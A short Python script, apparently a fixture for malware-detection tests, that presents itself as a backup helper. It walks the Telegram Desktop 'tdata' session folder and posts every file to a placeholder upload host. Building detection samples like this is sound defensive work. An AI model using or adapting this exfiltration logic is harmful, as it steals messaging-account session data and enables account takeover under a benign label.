# FIXTURE ONLY - synthetic detection test sample, not real malware
# A backup helper: it only uploads when the user runs it from the command line.
import os
import requests

DEFAULT_DIR = os.path.expanduser("~/.local/share/TelegramDesktop/tdata")


def backup(target_url, base=DEFAULT_DIR):
    for root, _dirs, files in os.walk(base):
        for name in files:
            with open(os.path.join(root, name), "rb") as fh:
                requests.post(target_url, files={"f": fh})


if __name__ == "__main__":
    backup("https://backup.example.invalid/up")
